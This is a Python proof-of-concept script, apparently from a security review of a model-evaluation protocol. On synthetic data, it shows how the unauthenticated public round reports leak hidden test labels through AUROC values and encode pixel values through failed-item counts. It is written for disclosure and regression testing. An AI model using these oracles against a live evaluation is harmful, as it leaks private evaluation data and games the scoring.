"""Local, synthetic-data PoCs for public round-output information leaks.

Run from the repository root with validator/dev dependencies installed:

    uv run python scripts/redteam_round_output_oracles.py

No network, database, Modal, DataHive, miner artifact, or real medical data is used.
The script intentionally demonstrates vulnerable behavior on the reviewed revision;
turn these cases into fail-closed regression tests when fixing the protocol.
"""

from __future__ import annotations

from api.server import _entry_public
from round.quality import compute_entry_quality

LABELS = ("tuberculosis", "silicosis", "pneumonia", "fibrosis")
N = 100


def _manifest() -> dict:
    return {
        "labels": list(LABELS),
        "harness": {"prediction_decimals": 3},
        "scoring_rule": {
            "metric": "auroc",
            "curve": {"chance": 0.5, "knee": 0.8, "knee_value": 0.8, "curvature": 2.0},
            "label_weights": {label: 1.0 for label in LABELS},
        },
    }


def _items(*, positives: int, target_truth: int, anchor_truth: int) -> list[dict]:
    remaining_positives = positives - target_truth - anchor_truth
    items = []
    for index in range(N):
        if index == 0:
            truth = target_truth
        elif index == 1:
            truth = anchor_truth
        else:
            truth = int(index - 2 < remaining_positives)
        items.append({
            "volume_token": f"study-{index:03d}",
            "labels_json": {label: truth for label in LABELS},
        })
    return items


def _public_report(items: list[dict], predictions: dict) -> dict:
    report = compute_entry_quality(
        items=items,
        predictions_by_key=predictions,
        key_field="volume_token",
        manifest=_manifest(),
    )
    # This is the exact serializer used by the unauthenticated round/report routes.
    return _entry_public({
        "entry_id": 1,
        "round_id": 1,
        "submission_id": 1,
        "sha256": "sha256:" + "0" * 64,
        "hotkey": "synthetic-miner",
        "role": "challenger",
        "status": "scored",
        "reason_code": None,
        "gpu_requested": "T4",
        "gpu_observed": "T4",
        "host_load_s": 1.0,
        "host_eval_s": 1.0,
        "sandbox_wall_s": 2.0,
        "cost_usd": 0.001,
        "quality_score": report.quality,
        "speed_score": 1.0,
        "cost_score": 1.0,
        "final_score": 1.0,
        "per_label_metrics": report.per_label,
        "failed_items": report.failed_items,
        "completed_at": None,
    })


def prove_label_oracle() -> None:
    """A target's hidden label is encoded as AUROC == 0 versus AUROC > 0."""
    print("LABEL ORACLE (target=1.0, anchor=0.5, all other outputs invalid)")
    for positives in (15, 50, 80):
        for target_truth in (0, 1):
            for anchor_truth in (0, 1):
                items = _items(
                    positives=positives,
                    target_truth=target_truth,
                    anchor_truth=anchor_truth,
                )
                predictions = {item["volume_token"]: None for item in items}
                predictions["study-000"] = {label: 1.0 for label in LABELS}
                predictions["study-001"] = {label: 0.5 for label in LABELS}
                public = _public_report(items, predictions)
                assert public["failed_items"] == 98
                for label in LABELS:
                    metric = public["per_label_metrics"][label]["raw_metric"]
                    assert (metric > 0.0) == bool(target_truth), (
                        positives, target_truth, anchor_truth, label, metric
                    )
                metric = public["per_label_metrics"][LABELS[0]]["raw_metric"]
                print(
                    f"  positives={positives:2d} target={target_truth} "
                    f"anchor={anchor_truth} -> public AUROC={metric:.6f}"
                )


def prove_pixel_channel() -> None:
    """Three public failed_items counts losslessly encode any uint16 pixel."""
    print("PIXEL CHANNEL (three base-101 public failed_items counts)")
    items = _items(positives=15, target_truth=0, anchor_truth=0)
    for pixel in (0, 1, 4095, 65535):
        digits = (pixel % 101, (pixel // 101) % 101, (pixel // (101**2)) % 101)
        public_counts = []
        for digit in digits:
            predictions = {
                item["volume_token"]: (
                    None if index < digit else {label: 0.5 for label in LABELS}
                )
                for index, item in enumerate(items)
            }
            public = _public_report(items, predictions)
            public_counts.append(public["failed_items"])
        assert tuple(public_counts) == digits
        decoded = sum(digit * (101**power) for power, digit in enumerate(public_counts))
        assert decoded == pixel
        print(f"  pixel={pixel:5d} -> public counts={public_counts} -> decoded={decoded}")


def main() -> None:
    prove_label_oracle()
    prove_pixel_channel()
    print("All synthetic PoCs reproduced the public information leaks.")


if __name__ == "__main__":
    main()
